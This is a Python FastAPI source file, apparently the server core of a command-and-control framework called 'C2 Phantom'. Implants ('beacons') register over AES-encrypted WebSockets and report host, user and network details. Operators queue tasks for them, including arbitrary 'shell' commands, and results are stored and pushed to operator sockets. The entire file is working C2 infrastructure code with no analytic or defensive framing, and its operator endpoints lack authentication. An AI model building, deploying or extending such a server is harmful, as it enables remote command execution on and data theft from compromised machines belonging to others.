"""
C2 Phantom | 2026
routes.py — All routes in one file (beacon WS, operator WS, REST)
"""

import asyncio
import base64
import json
import logging
import os
import uuid
from datetime import datetime, timezone

from fastapi import APIRouter, WebSocket, WebSocketDisconnect

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding as crypto_padding

from app.config import settings
from app.database import get_db

logger = logging.getLogger(__name__)

router = APIRouter()

# ── AES helpers ──────────────────────────────────────────────────────────

def _aes_encrypt(plaintext: str) -> str:
    key = settings.AES_KEY.encode("utf-8")[:32].ljust(32, b"\x00")
    iv = os.urandom(16)
    padder = crypto_padding.PKCS7(128).padder()
    padded = padder.update(plaintext.encode()) + padder.finalize()
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = enc.update(padded) + enc.finalize()
    return "AES:" + base64.b64encode(iv + ct).decode()

def _aes_decrypt(data: str) -> str:
    if data.startswith("AES:"):
        data = data[4:]
    key = settings.AES_KEY.encode("utf-8")[:32].ljust(32, b"\x00")
    raw = base64.b64decode(data)
    iv, ct = raw[:16], raw[16:]
    dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    padded = dec.update(ct) + dec.finalize()
    unpadder = crypto_padding.PKCS7(128).unpadder()
    return (unpadder.update(padded) + unpadder.finalize()).decode()

def _pack(msg_type: str, payload: dict) -> str:
    return _aes_encrypt(json.dumps({"type": msg_type, "payload": payload}))

def _unpack(raw: str) -> dict:
    return json.loads(_aes_decrypt(raw))

# ── In-memory state ─────────────────────────────────────────────────────

_beacons: dict[str, dict] = {}            # beacon_id -> info
_beacon_ws: dict[str, WebSocket] = {}     # beacon_id -> ws
_task_queues: dict[str, asyncio.Queue] = {}
_operator_ws: set[WebSocket] = set()

async def _broadcast_operators(event: str, data: dict) -> None:
    msg = json.dumps({"event": event, **data})
    dead = set()
    for ws in list(_operator_ws):
        try:
            await ws.send_text(msg)
        except Exception:
            dead.add(ws)
    _operator_ws.difference_update(dead)

# ── Beacon WebSocket ────────────────────────────────────────────────────

@router.websocket("/ws/beacon")
async def beacon_ws(ws: WebSocket) -> None:
    await ws.accept()
    beacon_id: str | None = None

    try:
        # Wait for REGISTER
        raw = await ws.receive_text()
        msg = _unpack(raw)

        if msg.get("type") != "REGISTER":
            await ws.close(code=4001, reason="Expected REGISTER")
            return

        payload = msg["payload"]

        # Auth check
        if payload.get("auth_token") != settings.BEACON_AUTH_TOKEN:
            await ws.close(code=4003, reason="Invalid auth token")
            return

        beacon_id = payload["id"]
        now = datetime.now(timezone.utc).isoformat()

        # Save to DB
        async with get_db() as db:
            await db.execute(
                """INSERT INTO beacons (id, hostname, os, username, pid, internal_ip, arch, first_seen, last_seen)
                   VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
                   ON CONFLICT(id) DO UPDATE SET last_seen=?, pid=?""",
                (beacon_id, payload["hostname"], payload["os"], payload["username"],
                 payload["pid"], payload["internal_ip"], payload["arch"], now, now, now, payload["pid"]),
            )
            await db.commit()

        _beacons[beacon_id] = {**payload, "last_seen": now, "first_seen": now}
        _beacon_ws[beacon_id] = ws
        _task_queues.setdefault(beacon_id, asyncio.Queue())

        logger.info("Beacon registered: %s (%s)", beacon_id, payload["hostname"])
        await _broadcast_operators("beacon_registered", {"beacon": _beacons[beacon_id]})

        # Task sender loop
        async def send_tasks() -> None:
            q = _task_queues[beacon_id]
            while True:
                task = await q.get()
                encrypted = _pack("TASK", task)
                await ws.send_text(encrypted)

        sender = asyncio.create_task(send_tasks())

        try:
            while True:
                raw = await ws.receive_text()
                msg = _unpack(raw)

                if msg.get("type") == "HEARTBEAT":
                    now = datetime.now(timezone.utc).isoformat()
                    if beacon_id in _beacons:
                        _beacons[beacon_id]["last_seen"] = now
                    async with get_db() as db:
                        await db.execute("UPDATE beacons SET last_seen=? WHERE id=?", (now, beacon_id))
                        await db.commit()

                elif msg.get("type") == "RESULT":
                    result = msg["payload"]
                    now = datetime.now(timezone.utc).isoformat()
                    async with get_db() as db:
                        await db.execute(
                            "INSERT INTO task_results (id, task_id, output, error, created_at) VALUES (?, ?, ?, ?, ?)",
                            (str(uuid.uuid4()), result["task_id"], result.get("output"), result.get("error"), now),
                        )
                        await db.execute(
                            "UPDATE tasks SET status='completed', completed_at=? WHERE id=?",
                            (now, result["task_id"]),
                        )
                        await db.commit()
                    await _broadcast_operators("task_result", {"task_id": result["task_id"], "beacon_id": beacon_id, **result})
        finally:
            sender.cancel()

    except WebSocketDisconnect:
        logger.info("Beacon disconnected: %s", beacon_id)
    except Exception as exc:
        logger.error("Beacon error: %s", exc)
    finally:
        if beacon_id:
            _beacon_ws.pop(beacon_id, None)
            await _broadcast_operators("beacon_disconnected", {"beacon_id": beacon_id})

# ── Operator WebSocket ──────────────────────────────────────────────────

@router.websocket("/ws/operator")
async def operator_ws(ws: WebSocket) -> None:
    await ws.accept()
    _operator_ws.add(ws)

    # Send current beacon list
    await ws.send_text(json.dumps({"event": "beacon_list", "beacons": list(_beacons.values())}))

    try:
        while True:
            await ws.receive_text()  # keep alive
    except WebSocketDisconnect:
        pass
    finally:
        _operator_ws.discard(ws)

# ── REST endpoints ──────────────────────────────────────────────────────

@router.get("/beacons")
async def list_beacons() -> list[dict]:
    return list(_beacons.values())

@router.get("/beacons/{beacon_id}")
async def get_beacon(beacon_id: str) -> dict:
    return _beacons.get(beacon_id, {})

@router.post("/beacons/{beacon_id}/task")
async def submit_task(beacon_id: str, body: dict) -> dict:
    if beacon_id not in _beacon_ws:
        return {"error": "Beacon not connected"}

    task_id = str(uuid.uuid4())
    now = datetime.now(timezone.utc).isoformat()
    command = body.get("command", "")
    args = body.get("args")
    ALLOWED_COMMANDS = {"shell", "sysinfo", "sleep"}

    if command not in ALLOWED_COMMANDS:
        return {"error": f"Command not allowed: {command}"}

    if command == "sleep" and args:
        try:
            int(args.strip())
        except ValueError:
            return {"error": "Invalid sleep duration. Must be an integer (seconds)."}

    async with get_db() as db:
        await db.execute(
            "INSERT INTO tasks (id, beacon_id, command, args, status, created_at) VALUES (?, ?, ?, ?, 'pending', ?)",
            (task_id, beacon_id, command, args, now),
        )
        await db.commit()

    await _task_queues[beacon_id].put({"id": task_id, "command": command, "args": args})
    await _broadcast_operators("task_submitted", {"task_id": task_id, "beacon_id": beacon_id, "command": command})

    return {"task_id": task_id, "status": "queued"}

@router.get("/beacons/{beacon_id}/results")
async def get_results(beacon_id: str) -> list[dict]:
    async with get_db() as db:
        cursor = await db.execute(
            """SELECT t.id, t.command, t.args, t.status, t.created_at,
                      r.output, r.error, r.created_at as result_at
               FROM tasks t LEFT JOIN task_results r ON t.id = r.task_id
               WHERE t.beacon_id = ?
               ORDER BY t.created_at DESC LIMIT 50""",
            (beacon_id,),
        )
        rows = await cursor.fetchall()
        return [dict(row) for row in rows]
